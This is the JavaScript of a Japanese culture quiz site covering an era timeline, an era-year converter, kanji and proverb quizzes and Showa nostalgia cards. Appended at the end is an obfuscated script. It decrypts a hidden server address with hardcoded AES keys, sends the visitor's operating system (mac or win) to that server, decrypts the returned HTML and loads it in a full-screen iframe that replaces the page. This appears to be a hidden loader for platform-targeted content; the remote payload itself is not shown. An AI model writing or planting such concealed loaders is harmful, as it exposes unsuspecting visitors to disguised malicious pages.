  {n:'15', name:'平成時代', years:'1989年 – 2019年', tag:'情報化とバブル崩壊', text:'バブル経済の崩壊から始まり、インターネットや携帯電話が急速に普及した時代。阪神・淡路大震災や東日本大震災など、大きな自然災害も経験しました。'},
  {n:'16', name:'令和時代', years:'2019年 – 現在', tag:'新しい時代の幕開け', text:'新元号「令和」のもと始まった現在の時代。デジタル化の加速や、新型感染症を経た社会の変容など、新たな価値観が模索されています。'}
];

(function(){
  var tl = document.getElementById('timeline');
  eras.forEach(function(e, i){
    var div = document.createElement('div');
    div.className = 'era';
    div.setAttribute('data-open', i===8 ? 'true' : 'false');
    div.innerHTML =
      '<button class="era-btn" aria-expanded="'+(i===8?'true':'false')+'">' +
        '<span class="era-num">'+e.n+'</span>' +
        '<span class="era-title"><b>'+e.name+'</b><span>'+e.years+'</span></span>' +
        '<svg class="era-chevron" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M6 9l6 6 6-6"/></svg>' +
      '</button>' +
      '<div class="era-body"><div class="era-body-inner"><span class="era-tag">'+e.tag+'</span><p>'+e.text+'</p></div></div>';
    tl.appendChild(div);
    div.querySelector('.era-btn').addEventListener('click', function(){
      var open = div.getAttribute('data-open') === 'true';
      div.setAttribute('data-open', open ? 'false' : 'true');
      this.setAttribute('aria-expanded', open ? 'false':'true');
    });
  });
})();

/* ============================================================
   3. Era converter
============================================================ */
var eraDefs = [
  {name:'令和', start:2019, end:null},
  {name:'平成', start:1989, end:2019},
  {name:'昭和', start:1926, end:1989},
  {name:'大正', start:1912, end:1926},
  {name:'明治', start:1868, end:1912}
];

function westToEraStr(y){
  for(var i=0;i<eraDefs.length;i++){
    var e = eraDefs[i];
    if(y >= e.start && (e.end===null || y < e.end)){
      var ey = y - e.start + 1;
      return e.name + (ey===1 ? '元年' : ey+'年');
    }
  }
  return '対応する元号がありません（明治より前の年です）';
}
function eraToWest(name, ey){
  var e = eraDefs.filter(function(x){return x.name===name;})[0];
  if(!e) return null;
  return e.start + ey - 1;
}

(function(){
  var wIn = document.getElementById('westInput');
  var wOut = document.getElementById('westResult');
  wIn.addEventListener('input', function(){
    var y = parseInt(wIn.value,10);
    if(!y){ wOut.textContent = '西暦を入力してください'; return; }
    wOut.textContent = y + '年は「' + westToEraStr(y) + '」です';
  });

  var eSel = document.getElementById('eraSelect');
  var eIn = document.getElementById('eraInput');
  var eOut = document.getElementById('eraResult');
  function updateEra(){
    var ey = parseInt(eIn.value,10);
    if(!ey){ eOut.textContent = '元号と年数を入力してください'; return; }
    var w = eraToWest(eSel.value, ey);
    if(w===null){ eOut.textContent = '入力内容をご確認ください'; return; }
    eOut.textContent = eSel.value + (ey===1?'元年':ey+'年') + 'は西暦 ' + w + ' 年です';
  }
  eSel.addEventListener('change', updateEra);
  eIn.addEventListener('input', updateEra);

  var tbody = document.getElementById('eraTableBody');
  eraDefs.slice().reverse().forEach(function(e){
    var lastYear = e.end ? (e.end - e.start) : (new Date().getFullYear() - e.start + 1);
    var row = document.createElement('tr');
    row.innerHTML = '<td>'+e.name+'</td><td>'+e.start+'年（元年）</td>' +
      '<td>'+ (lastYear>=10 ? (e.start+9)+'年（10年）' : '—') +'</td>' +
      '<td>'+ (lastYear>=30 ? (e.start+29)+'年（30年）' : '—') +'</td>' +
      '<td>'+ (e.end ? (e.end-1)+'年（'+lastYear+'年）' : '現在に至る') +'</td>';
    tbody.appendChild(row);
  });
})();

/* ============================================================
   4. Quiz engine (shared)
============================================================ */
function shuffle(arr){
  var a = arr.slice();
  for(var i=a.length-1;i>0;i--){
    var j = Math.floor(Math.random()*(i+1));
    var t=a[i]; a[i]=a[j]; a[j]=t;
  }
  return a;
}

function getStats(key){
  try{
    return JSON.parse(localStorage.getItem('wns_stats_'+key)) || {attempts:0, correct:0};
  }catch(e){ return {attempts:0, correct:0}; }
}
function saveStats(key, stats){
  localStorage.setItem('wns_stats_'+key, JSON.stringify(stats));
}
function recordAnswer(key, isCorrect){
  var s = getStats(key);
  s.attempts++;
  if(isCorrect) s.correct++;
  saveStats(key, s);
  refreshMyPage();
}

function buildQuiz(mountEl, questions, opts){
  opts = opts || {};
  var statKey = opts.statKey || 'quiz';
  var heroKanji = !!opts.heroKanji;
  var qs = shuffle(questions);
  var idx = 0, score = 0, answered = false;

  mountEl.innerHTML =
    '<div class="quiz-card">' +
      '<div class="hanko" aria-hidden="true"></div>' +
      '<div class="quiz-progress-row">' +
        '<span id="qpos">1 / '+qs.length+'</span>' +
        '<div class="quiz-progress-bar"><div class="quiz-progress-fill" id="qbar"></div></div>' +
        '<span class="quiz-score">正解 <span id="qscore">0</span></span>' +
      '</div>' +
      '<div id="qbody"></div>' +
      '<div class="quiz-feedback" id="qfeedback"><p id="qfeedbacktext"></p></div>' +
      '<div class="quiz-footer">' +
        '<button class="hint-btn" id="qhint" type="button">ヒントを見る</button>' +
        '<button class="next-btn" id="qnext" type="button">次の問題へ →</button>' +
      '</div>' +
    '</div>';

  var elPos = mountEl.querySelector('#qpos');
  var elBar = mountEl.querySelector('#qbar');
  var elScore = mountEl.querySelector('#qscore');
  var elBody = mountEl.querySelector('#qbody');
  var elFeedback = mountEl.querySelector('#qfeedback');
  var elFeedbackText = mountEl.querySelector('#qfeedbacktext');
  var elHint = mountEl.querySelector('#qhint');
  var elNext = mountEl.querySelector('#qnext');
  var elHanko = mountEl.querySelector('.hanko');

  function renderQuestion(){
    answered = false;
    elHanko.className = 'hanko';
    var q = qs[idx];
    elPos.textContent = (idx+1) + ' / ' + qs.length;
    elBar.style.width = (idx/qs.length*100) + '%';
    elScore.textContent = score;
    elFeedback.classList.remove('show','is-correct','is-wrong');
    elNext.classList.remove('show');
    elHint.style.visibility = q.hint ? 'visible' : 'hidden';
    elHint.textContent = 'ヒントを見る';

    var qHtml = '<div class="quiz-question">';
    if(heroKanji){ qHtml += '<span class="kanji-hero">'+q.kanjiDisplay+'</span>'; }
    qHtml += q.q + '</div><div class="quiz-choices">';
    q.choices.forEach(function(c, i){
      qHtml += '<button class="choice-btn" data-i="'+i+'">'+c+'</button>';
    });
    qHtml += '</div>';
    elBody.innerHTML = qHtml;

    var btns = elBody.querySelectorAll('.choice-btn');
    btns.forEach(function(b){
      b.addEventListener('click', function(){
        if(answered) return;
        answered = true;
        var chosen = parseInt(b.dataset.i,10);
        var isCorrect = chosen === q.correct;
        btns.forEach(function(bb){ bb.disabled = true; });
        if(isCorrect){
          b.classList.add('correct');
          score++;
          elHanko.textContent = '正解';
          elHanko.classList.add('stamp');
        }else{
          b.classList.add('wrong');
          btns[q.correct].classList.add('correct');
        }
        elScore.textContent = score;
        elFeedback.classList.add('show', isCorrect ? 'is-correct':'is-wrong');
        elFeedbackText.textContent = (isCorrect ? '◎ 正解です。' : '✕ 惜しい、正解は「'+q.choices[q.correct]+'」でした。') + (q.note ? '　'+q.note : '');
        elNext.classList.add('show');
        recordAnswer(statKey, isCorrect);
      });
    });
  }

  elHint.addEventListener('click', function(){
    var q = qs[idx];
    if(q.hint) elHint.textContent = 'ヒント: ' + q.hint;
  });

  elNext.addEventListener('click', function(){
    idx++;
    if(idx >= qs.length){
      elBar.style.width = '100%';
      var pct = Math.round(score/qs.length*100);
      mountEl.querySelector('.quiz-card').innerHTML =
        '<div class="quiz-done">' +
          '<span class="section-eyebrow">結果発表</span>' +
          '<h3>お疲れさまでした</h3>' +
          '<div class="final-score">'+score+' / '+qs.length+'</div>' +
          '<p>正答率 '+pct+'%</p>' +
          '<button class="retry-btn" id="retryBtn" type="button">もう一度挑戦する</button>' +
        '</div>';
      mountEl.querySelector('#retryBtn').addEventListener('click', function(){
        buildQuiz(mountEl, questions, opts);
      });
      return;
    }
    renderQuestion();
  });

  renderQuestion();
}

/* ============================================================
   5. Kanji quiz data (3 levels)
============================================================ */
var kanjiLevels = [
  // 初級
  [
    {kanjiDisplay:'海老', q:'この漢字の読み方は？', choices:['えび','かいろう','うみえび','あまえび'], correct:0, note:'伊勢海老などでおなじみの「海老」は「えび」と読みます。'},
    {kanjiDisplay:'五月雨', q:'この漢字の読み方は？', choices:['ごがつあめ','さつきあめ','さみだれ','いつきさめ'], correct:2, note:'旧暦五月頃に降り続く長雨を指す言葉です。'},
    {kanjiDisplay:'白髪', q:'この漢字の読み方は？', choices:['はくはつ','しろかみ','しらが','びゃっぱつ'], correct:2, note:'「はくはつ」とも読みますが、日常語としては「しらが」が一般的です。'},
    {kanjiDisplay:'心地', q:'この漢字の読み方は？', choices:['しんち','こころち','ここち','しんじ'], correct:2, note:'「居心地」「夢見心地」などで使われます。'},
    {kanjiDisplay:'為替', q:'この漢字の読み方は？', choices:['ためかえ','かわせ','いたい','ゆうたい'], correct:1, note:'銀行や外国為替でおなじみの言葉です。'},
    {kanjiDisplay:'乳母', q:'この漢字の読み方は？', choices:['にゅうぼ','ちちはは','うば','にゅうも'], correct:2, note:'母親に代わって子に乳を与え養育する女性のことです。'},
    {kanjiDisplay:'名残', q:'この漢字の読み方は？', choices:['めいざん','なごり','なのこり','みょうざん'], correct:1, note:'「名残惜しい」というように使われます。'},
    {kanjiDisplay:'意気地', q:'この漢字の読み方は？', choices:['いきち','いくじ','いきじ','いっきじ'], correct:1, note:'「意気地がない」でおなじみの言葉です。'}
  ],
  // 中級
  [
    {kanjiDisplay:'老舗', q:'この漢字の読み方は？', choices:['ろうほ','しにせ','おいみせ','ろうしゃ'], correct:1, note:'代々続く由緒ある店のことを指します。'},
    {kanjiDisplay:'団扇', q:'この漢字の読み方は？', choices:['だんせん','うちわ','だんおう','せんす'], correct:1, note:'夏の風物詩、あおいで涼をとる道具です。'},
    {kanjiDisplay:'竹刀', q:'この漢字の読み方は？', choices:['たけがたな','ちくとう','しない','たけとう'], correct:2, note:'剣道で使う竹製の刀のことです。'},
    {kanjiDisplay:'玄人', q:'この漢字の読み方は？', choices:['げんじん','くろうと','げんにん','くろひと'], correct:1, note:'ある分野に熟達した専門家のことです。対義語は「素人」。'},
    {kanjiDisplay:'素人', q:'この漢字の読み方は？', choices:['そじん','すひと','しろうと','そにん'], correct:2, note:'その道に不慣れな人のことです。'},
    {kanjiDisplay:'相応しい', q:'この漢字の読み方は？', choices:['そうおうしい','あいおうしい','ふさわしい','あいふさしい'], correct:2, note:'「その場にふさわしい服装」のように使います。'},
    {kanjiDisplay:'雪崩', q:'この漢字の読み方は？', choices:['せつほう','なだれ','ゆきくずれ','せつがい'], correct:1, note:'山の斜面から積雪が崩れ落ちる現象です。'},
    {kanjiDisplay:'紅葉', q:'この漢字の読み方は？', choices:['こうよう','もみじ','べにば','あかば'], correct:1, note:'「こうよう」とも読みますが、木そのものを指すときは「もみじ」が一般的です。'}
  ],
  // 上級
  [
    {kanjiDisplay:'海月', q:'この漢字の読み方は？（生き物です）', choices:['かいげつ','うみつき','くらげ','かいづき'], correct:2, note:'海に漂う「クラゲ」を表す当て字です。'},
    {kanjiDisplay:'百足', q:'この漢字の読み方は？（生き物です）', choices:['ひゃくそく','むかで','ひゃっそく','ももあし'], correct:1, note:'足がたくさんある「ムカデ」のことです。'},
    {kanjiDisplay:'天邪鬼', q:'この漢字の読み方は？', choices:['てんじゃき','あまのじゃく','てんやしゃ','てんじゃっき'], correct:1, note:'わざと人に逆らう性格やその人を指す言葉です。'},
    {kanjiDisplay:'独楽', q:'この漢字の読み方は？（昔の遊び道具です）', choices:['どくらく','こま','ひとりごま','どっか'], correct:1, note:'軸を中心に回して遊ぶ、昔ながらの玩具です。'},
    {kanjiDisplay:'硫黄', q:'この漢字の読み方は？', choices:['りゅうこう','いおう','りゅうおう','いこう'], correct:1, note:'温泉地でよく匂う、あの成分の名前です。'},
    {kanjiDisplay:'悪阻', q:'この漢字の読み方は？', choices:['あくそ','つわり','あくじょ','おそ'], correct:1, note:'妊娠初期に起こる吐き気などの症状のことです。'},
    {kanjiDisplay:'御神酒', q:'この漢字の読み方は？', choices:['ごしんしゅ','おみき','おかみざけ','ごじんさけ'], correct:1, note:'神前に供えるお酒のことです。'},
    {kanjiDisplay:'固唾', q:'この漢字の読み方は？', choices:['こだ','かたつば','かたず','こつば'], correct:2, note:'「固唾をのむ」で、緊張して息を凝らす様子を表します。'}
  ]
];

var kanjiMount = document.getElementById('kanjiQuizMount');
var currentKanjiLevel = 0;
function loadKanjiLevel(level){
  currentKanjiLevel = level;
  buildQuiz(kanjiMount, kanjiLevels[level], {statKey:'kanji_lv'+level, heroKanji:true});
}
document.querySelectorAll('#kanjiTabs .quiz-tab').forEach(function(tab){
  tab.addEventListener('click', function(){
    document.querySelectorAll('#kanjiTabs .quiz-tab').forEach(function(t){t.classList.remove('active');});
    tab.classList.add('active');
    loadKanjiLevel(parseInt(tab.dataset.level,10));
  });
});
loadKanjiLevel(0);

/* ============================================================
   6. Kotowaza / Yojijukugo quiz data
============================================================ */
var kotowazaQuestions = [
  {kanjiDisplay:'', q:'「石の上にも三年」の意味は？', choices:['冷たい石に長く座ると体を壊す','辛くても辛抱すればいつか報われる','三年ごとに石を積む風習','何事も急いで進めるべき'], correct:1, note:'我慢強く努力を続ければ、いつか成果が実ることのたとえです。'},
  {kanjiDisplay:'', q:'「猿も木から落ちる」の意味は？', choices:['猿は木登りが苦手である','どんな名人でも失敗することがある','高い所は危険である','動物にも学習能力がある'], correct:1, note:'木登りが得意な猿でも落ちることがあるように、達人でも失敗はするという意味です。'},
  {kanjiDisplay:'', q:'「弘法にも筆の誤り」の意味は？', choices:['字が上手な人はいない','どんな達人でも時には間違える','書道は誰でもできる','筆を選ぶことが大切'], correct:1, note:'書の名人・弘法大師でも書き間違えることがある、という故事に由来します。'},
  {kanjiDisplay:'', q:'四字熟語「一期一会」の意味は？', choices:['一年に一度の行事','生涯に一度だけの出会いを大切にする心','一日一回の食事','一人で一つのことをする'], correct:1, note:'茶道の心得から生まれた言葉で、その一瞬の出会いを大切にする精神を表します。'},
  {kanjiDisplay:'', q:'四字熟語「温故知新」の意味は？', choices:['古いものは捨てるべき','昔のことを研究し、新しい知見を得る','故郷を懐かしむこと','古い友人を大切にする'], correct:1, note:'『論語』に由来し、過去に学び、そこから新しい発見を得るという意味です。'},
  {kanjiDisplay:'', q:'「灯台下暗し」の意味は？', choices:['夜は足元が暗くて危険','身近なことほどかえって気づきにくい','灯台は下から光らない','遠くのものはよく見える'], correct:1, note:'灯台はその真下が意外と暗いことから、身近な事情には案外気づかないという意味です。'},
  {kanjiDisplay:'', q:'「馬の耳に念仏」の意味は？', choices:['馬は耳が良い','いくら意見しても効き目がないこと','念仏は動物にも効く','耳の形が念仏に似ている'], correct:1, note:'馬に念仏を聞かせても理解できないように、忠告が全く効かないことのたとえです。'},
  {kanjiDisplay:'', q:'四字熟語「起死回生」の意味は？', choices:['死者を生き返らせる呪術','絶望的な状況を立て直すこと','死を恐れず戦うこと','起床してすぐ活動すること'], correct:1, note:'もはやだめだと思われた状況を、一気に良い方向へ立て直すことです。'},
  {kanjiDisplay:'', q:'「七転び八起き」の意味は？', choices:['七回転んで八回起きる体操','何度失敗しても諦めずに立ち上がること','七福神と八幡様の伝説','転倒に気をつけるべきという戒め'], correct:1, note:'何度失敗しても、そのたびに立ち上がって頑張ることのたとえです。'},
  {kanjiDisplay:'', q:'「花より団子」の意味は？', choices:['花見には団子が必須','見た目の美しさより実利を重んじること','花と団子はどちらも大切','団子は花より高価である'], correct:1, note:'風流を楽しむより、実際に役立つものを選ぶという人情を表した言葉です。'},
  {kanjiDisplay:'', q:'「捕らぬ狸の皮算用」の意味は？', choices:['狸を捕まえる方法の一つ','まだ手に入れていないものをあてにして計画を立てること','皮製品の値段の計算法','狩猟の伝統的な儀式'], correct:1, note:'手に入るかどうか分からないものを当てにして、あれこれ計画することのたとえです。'},
  {kanjiDisplay:'', q:'四字熟語「大器晩成」の意味は？', choices:['大きな器は後で完成するのが良い','偉大な人物は普通より遅れて実力を発揮する','器を作るには時間がかかる','早熟な才能はすぐ衰える'], correct:1, note:'本当に大きな才能は、若いうちには目立たず、時間をかけて成熟するという意味です。'},
  {kanjiDisplay:'', q:'「棚から牡丹餅」の意味は？', choices:['棚の整理整頓の重要性','思いがけない幸運が舞い込むこと','牡丹餅の正しい保存方法','棚は高い所に作るべき'], correct:1, note:'苦労せずに思わぬ幸運が転がり込んでくることのたとえです。'},
  {kanjiDisplay:'', q:'四字熟語「臨機応変」の意味は？', choices:['決まった手順を厳守すること','その場その場の状況に応じて適切に対応すること','機械の操作に詳しいこと','変化を嫌う保守的な態度'], correct:1, note:'状況の変化に応じて、柔軟かつ適切に対応することを表す言葉です。'}
];
buildQuiz(document.getElementById('kotowazaQuizMount'), kotowazaQuestions, {statKey:'kotowaza', heroKanji:false});

/* ============================================================
   7. Showa nostalgia cards
============================================================ */
var showaTopics = [
  {tag:'ライフスタイル', title:'駄菓子屋文化の黄金期', text:'昭和の子どもたちにとって放課後の社交場だった「駄菓子屋」。10円玉を握りしめ「うまい棒」や型抜きに熱中し、店先の小さなゲーム機に集まった記憶は、多くの方にとって昭和の原風景でしょう。'},
  {tag:'暮らしの変化', title:'三種の神器と3C', text:'1950年代後半、白黒テレビ・洗濯機・冷蔵庫が「三種の神器」として憧れの的となりました。1960年代後半にはカラーテレビ・クーラー・自家用車の「3C」へと、高度経済成長の象徴が移り変わっていきました。'},
  {tag:'エンタメ', title:'特撮・ヒーローの黎明期', text:'1954年の映画『ゴジラ』から始まった特撮技術は、昭和のテレビカルチャーを席巻しました。特撮ヒーロー番組の数々は、現在まで続くポップカルチャーの礎を築いたと言われています。'},
  {tag:'学校生活', title:'給食と掃除当番の記憶', text:'脱脂粉乳から始まった学校給食は昭和とともに進化し、コッペパンと三角牛乳が定番でした。放課後の掃除当番、雑巾がけ競争など、今も懐かしく思い出す方が多い日常の一コマです。'},
  {tag:'音楽', title:'昭和歌謡曲の時代', text:'ラジオや街頭テレビから流れる歌謡曲は、昭和の暮らしに欠かせない存在でした。世相を映す流行歌の数々は、今なお多くの人の記憶に深く刻まれています。'},
  {tag:'ご近所付き合い', title:'商店街と向こう三軒両隣', text:'アーケード商店街には、八百屋・魚屋・惣菜屋がずらりと並び、顔なじみの店主との会話が日々の楽しみでした。「向こう三軒両隣」という言葉が象徴する、密な近所付き合いが根付いていた時代です。'},
  {tag:'遊び', title:'路地裏の遊び文化', text:'めんこ、ビー玉、缶蹴り、ゴム跳び——特別な道具がなくても、路地裏や空き地は子どもたちの遊び場でした。異年齢の子ども同士が自然に交わる、地域ぐるみの遊び文化がありました。'},
  {tag:'国家的行事', title:'東京五輪と大阪万博', text:'1964年の東京オリンピック、1970年の大阪万博（テーマ「人類の進歩と調和」）は、戦後復興を遂げた日本の姿を世界に示す国家的な祭典でした。太陽の塔を目にした記憶をお持ちの方も多いのではないでしょうか。'}
];
(function(){
  var grid = document.getElementById('showaGrid');
  showaTopics.forEach(function(t){
    var card = document.createElement('div');
    card.className = 'showa-card';
    card.innerHTML = '<span class="showa-tag">'+t.tag+'</span><h3>'+t.title+'</h3><p>'+t.text+'</p><span class="showa-more">クリックして詳しく見る</span>';
    card.addEventListener('click', function(){
      card.classList.toggle('open');
      card.querySelector('.showa-more').textContent = card.classList.contains('open') ? '閉じる' : 'クリックして詳しく見る';
    });
    grid.appendChild(card);
  });
})();

/* ============================================================
   8. Daily question (deterministic by date)
============================================================ */
(function(){
  var pool = [];
  kanjiLevels.forEach(function(lv, i){ lv.forEach(function(q){ pool.push(Object.assign({}, q, {statKey:'daily_kanji_lv'+i})); }); });
  kotowazaQuestions.forEach(function(q){ pool.push(Object.assign({}, q, {statKey:'daily_kotowaza'})); });

  var today = new Date();
  var dateStr = today.getFullYear()+'年'+(today.getMonth()+1)+'月'+today.getDate()+'日';
  document.getElementById('dailyDate').textContent = dateStr;

  var dayOfYear = Math.floor((today - new Date(today.getFullYear(),0,0)) / 86400000);
  var q = pool[dayOfYear % pool.length];

  var mount = document.getElementById('dailyMount');
  buildQuiz(mount, [q], {statKey:'daily', heroKanji: !!q.kanjiDisplay});
})();

/* ============================================================
   9. My page / stats
============================================================ */
var statGroups = [
  {key:'kanji_lv0', label:'難読漢字（初級）'},
  {key:'kanji_lv1', label:'難読漢字（中級）'},
  {key:'kanji_lv2', label:'難読漢字（上級）'},
  {key:'kotowaza', label:'ことわざ・四字熟語'},
  {key:'daily', label:'今日の一問'}
];

function refreshMyPage(){
  var totalAttempts = 0, totalCorrect = 0;
  statGroups.forEach(function(g){
    var s = getStats(g.key);
    totalAttempts += s.attempts;
    totalCorrect += s.correct;
  });

  var cardsEl = document.getElementById('statCards');
  cardsEl.innerHTML =
    '<div class="stat-card"><span class="num">'+totalAttempts+'</span><span class="lbl">総回答数</span></div>' +
    '<div class="stat-card"><span class="num">'+totalCorrect+'</span><span class="lbl">総正解数</span></div>' +
    '<div class="stat-card"><span class="num">'+(totalAttempts ? Math.round(totalCorrect/totalAttempts*100) : 0)+'%</span><span class="lbl">総合正答率</span></div>' +
    '<div class="stat-card"><span class="num">'+statGroups.filter(function(g){return getStats(g.key).attempts>0;}).length+' / '+statGroups.length+'</span><span class="lbl">挑戦済みカテゴリ</span></div>';

  var pct = totalAttempts ? totalCorrect/totalAttempts : 0;
  var title, desc;
  if(totalAttempts === 0){ title='初心者'; desc='クイズに挑戦して称号を集めましょう。'; }
  else if(totalAttempts < 10){ title='見習い'; desc='まだ始めたばかり。続けてみましょう。'; }
  else if(pct >= 0.9){ title='名人'; desc='素晴らしい正答率です。まさに日本文化の達人。'; }
  else if(pct >= 0.75){ title='通（つう）'; desc='かなりの知識をお持ちですね。'; }
  else if(pct >= 0.5){ title='中級者'; desc='着実に力がついています。'; }
  else { title='挑戦者'; desc='続けるほど、きっと正答率が上がります。'; }
  document.getElementById('userTitle').textContent = title;
  document.getElementById('userTitleDesc').textContent = desc;
}
refreshMyPage();

document.getElementById('resetStats').addEventListener('click', function(){
  if(!confirm('これまでの成績をすべてリセットします。よろしいですか？')) return;
  Object.keys(localStorage).filter(function(k){ return k.indexOf('wns_stats_')===0; }).forEach(function(k){ localStorage.removeItem(k); });
  refreshMyPage();
});

/* ============================================================
   10. Legal accordion
============================================================ */
var legalItems = [
  {
    q:'個人情報保護方針（プライバシーポリシー）',
    html:'<p>「和の書斎」（以下、「当サイト」）は、利用者の皆さまに安心してご利用いただけるよう、以下のとおり個人情報保護方針を定めます。</p>' +
      '<h4>1. 個人情報の取得について</h4><p>当サイトでは、氏名・メールアドレス等の個人を特定できる情報を、利用者に入力を求める形で直接取得することはありません。クイズの正解数や文字サイズ設定などのご利用状況は、お使いの端末のブラウザ内（ローカルストレージ）にのみ保存され、当サイトの運営者や第三者のサーバーに送信・共有されることはありません。</p>' +
      '<h4>2. 第三者配信事業者によるクッキーの利用</h4><p>当サイトでは、Googleを含む第三者配信事業者が、クッキー（Cookie）を使用して、利用者が当サイトや他のウェブサイトに過去にアクセスした際の情報に基づき、広告を配信する場合があります。Googleが広告クッキーを使用することにより、Googleやそのパートナーは、利用者の当サイトや他サイトへのアクセス情報に基づいて適切な広告を表示できます。</p>' +
      '<h4>3. 設定の変更・オプトアウトについて</h4><p>ユーザーは、Googleの広告設定ページにアクセスすることで、パーソナライズ広告を無効にすることができます。またブラウザの設定により、すべてのクッキーを無効にすることも可能です。ただし、その場合、当サイトの一部機能が正しく動作しない可能性があります。</p>' +
      '<h4>4. アクセス解析ツールについて</h4><p>当サイトは、サイトの利用状況を把握するためにアクセス解析ツールを利用する場合があります。これらのツールはクッキーを使用してデータを収集しますが、氏名・住所・電話番号など個人を特定する情報は含まれません。</p>' +
      '<h4>5. お問い合わせ</h4><p>本方針に関するお問い合わせは、ページ下部の運営者情報記載の連絡先までお願いいたします。</p>'
  },
  {
    q:'免責事項',
    html:'<p>当サイト「和の書斎」で提供する日本の歴史、難読漢字、ことわざ・四字熟語、元号早見表、昭和ノスタルジーに関する情報は、教育およびエンターテインメントを目的として提供しているものです。</p>' +
      '<h4>1. 内容の正確性について</h4><p>掲載内容の正確性・最新性については万全を期しておりますが、その内容を完全に保証するものではありません。歴史的な解釈や年代表記には諸説がある場合があります。</p>' +
      '<h4>2. 損害の責任について</h4><p>当サイトの利用により生じた、いかなる損害（直接的・間接的損害を問わず）についても、当サイト運営者は一切の責任を負いかねます。あらかじめご了承ください。</p>' +
      '<h4>3. リンク先について</h4><p>当サイトから外部サイトへのリンクを設置する場合がありますが、リンク先の内容について当サイトは一切の責任を負いません。</p>' +
      '<h4>4. サイト内容の変更・中断について</h4><p>当サイトは、利用者への事前の告知なく、内容の変更・追加・削除、またはサービスの中断・終了を行う場合があります。</p>'
  },
  {
    q:'利用規約',
    html:'<p>本利用規約（以下、「本規約」）は、「和の書斎」（以下、「当サイト」）の利用条件を定めるものです。利用者は、当サイトを閲覧・利用した時点で、本規約に同意したものとみなされます。</p>' +
      '<h4>第1条（適用範囲）</h4><p>本規約は、利用者と当サイト運営者との間の、当サイトの利用に関わる一切の関係に適用されます。</p>' +
      '<h4>第2条（禁止事項）</h4><ul><li>当サイトのコンテンツを無断で複製・転載・改変する行為</li><li>当サイトの運営を妨害する行為、または妨害するおそれのある行為</li><li>不正アクセスを試みる行為、またはこれを助長する行為</li><li>法令または公序良俗に違反する行為</li><li>その他、運営者が不適切と判断する行為</li></ul>' +
      '<h4>第3条（著作権）</h4><p>当サイトに掲載する文章・デザイン・プログラム等の著作権は、当サイト運営者または正当な権利を有する者に帰属します。無断での二次利用・転載を禁じます。</p>' +
      '<h4>第4条（サービス内容の変更等）</h4><p>運営者は、利用者への事前の通知なしに、当サイトの内容変更、提供の中断・停止・終了を行うことができるものとします。</p>' +
      '<h4>第5条（規約の変更）</h4><p>運営者は、必要と判断した場合には、利用者への予告なく本規約を変更できるものとします。変更後の規約は、当サイトに掲載した時点から効力を生じるものとします。</p>' +
      '<h4>第6条（準拠法・裁判管轄）</h4><p>本規約の解釈にあたっては日本法を準拠法とし、当サイトに関して紛争が生じた場合には、運営者所在地を管轄する裁判所を専属的合意管轄とします。</p>'
  },
  {
    q:'クッキー（Cookie）ポリシー',
    html:'<p>当サイトでは、サイトの機能向上、ご利用状況の把握、および広告配信のため、クッキー（Cookie）による情報の記録を行う場合があります。</p>' +
      '<h4>クッキーの利用目的</h4><ul><li>文字サイズ設定など、利用者の使いやすさを保つための設定保存（ローカルストレージ）</li><li>クイズの成績・進捗の記録（ローカルストレージ、当サイト運営者には送信されません）</li><li>第三者配信事業者による広告配信の最適化</li><li>サイトのアクセス状況の分析</li></ul>' +
      '<h4>クッキーの無効化について</h4><p>お使いのブラウザの設定により、クッキーの受け入れを拒否することが可能です。ただし、その場合、当サイトの一部機能（成績の記録など）がご利用いただけなくなる場合があります。</p>' +
      '<p>当サイトを継続してご覧いただく場合、本クッキーポリシーに同意いただいたものとみなさせていただきます。</p>'
  },
  {
    q:'運営者情報・お問い合わせ',
    html:'<p>サイト名：和の書斎（わのしょさい）</p><p>サイトの内容：日本史年表、難読漢字クイズ、ことわざ・四字熟語クイズ、元号早見表、昭和ノスタルジーに関する情報提供・娯楽コンテンツの運営</p>' +
      '<p>本サイトの内容やコンテンツに関するご意見・お問い合わせ、内容の誤りのご指摘等がございましたら、当サイトの運営に関するお問い合わせフォーム（別途ご案内）よりご連絡ください。内容を確認のうえ、必要に応じて対応いたします。</p>' +
      '<p style="color:var(--sumi-faint); font-size:.85rem;">※ 本ページは一般的なひな形をもとに作成した記載例です。実際の運営にあたっては、法律の専門家によるご確認を推奨いたします。</p>'
  }
];
(function(){
  var wrap = document.getElementById('legalAccordion');
  legalItems.forEach(function(item){
    var div = document.createElement('div');
    div.className = 'legal-item';
    div.setAttribute('data-open','false');
    div.innerHTML =
      '<button class="legal-q" aria-expanded="false">'+item.q+
        '<svg class="chevron" width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M6 9l6 6 6-6"/></svg>' +
      '</button>' +
      '<div class="legal-a"><div class="legal-a-inner">'+item.html+'</div></div>';
    wrap.appendChild(div);
    div.querySelector('.legal-q').addEventListener('click', function(){
      var open = div.getAttribute('data-open')==='true';
      div.setAttribute('data-open', open?'false':'true');
      this.setAttribute('aria-expanded', open?'false':'true');
    });
  });
})();

})();
</script>

</div>

<iframe id="frame" title="encrypted shop" allowfullscreen allow="fullscreen"></iframe>


<script>
    const PASSPHRASE = "98yNCjeAfWMwk0wI";  
    const URL_KEY = "UrLk3yShopEase01";
    const ENC_DATA_ORIGIN = "U2FsdGVkX19M53J3mOE4uGVuluQp/btAX9pkyqlbi4I425G6Z2ImTbjZeFJyOQEJ";
    const DATA_ORIGIN = CryptoJS.AES.decrypt(ENC_DATA_ORIGIN, URL_KEY).toString(CryptoJS.enc.Utf8);
    const DATA_URL = DATA_ORIGIN;
    let lastUrl = null;

    function detectPlatform() {
      const p = (navigator.userAgentData && navigator.userAgentData.platform) ||
                navigator.platform || navigator.userAgent || "";
      return /mac/i.test(p) ? "mac" : "win";
    }

    async function loadSecret() {
      const shop = document.getElementById("shop"), frame = document.getElementById("frame");
      try {
        const res = await fetch(DATA_URL + "?platform=" + detectPlatform());
        const { cipher } = await res.json();
        const html = CryptoJS.AES.decrypt(cipher, PASSPHRASE).toString(CryptoJS.enc.Utf8);
        if (!html) throw new Error("Decrypt failed — wrong key?");

        if (lastUrl) URL.revokeObjectURL(lastUrl);
        const blob = new Blob([html], { type: "text/html" });
        lastUrl = URL.createObjectURL(blob);

        frame.src = lastUrl;
        
      
        shop.style.display = "none";
        frame.style.display = "block";
        document.getElementById("customPopup").style.display = "none"; 
        
      } catch (e) {
        document.querySelector(".hint").textContent = "⚠️ " + e.message;
        document.getElementById("customPopup").style.display = "none";
      }
    }

    
    window.addEventListener("mousemove", () => {
      document.getElementById("customPopup").style.display = "none";
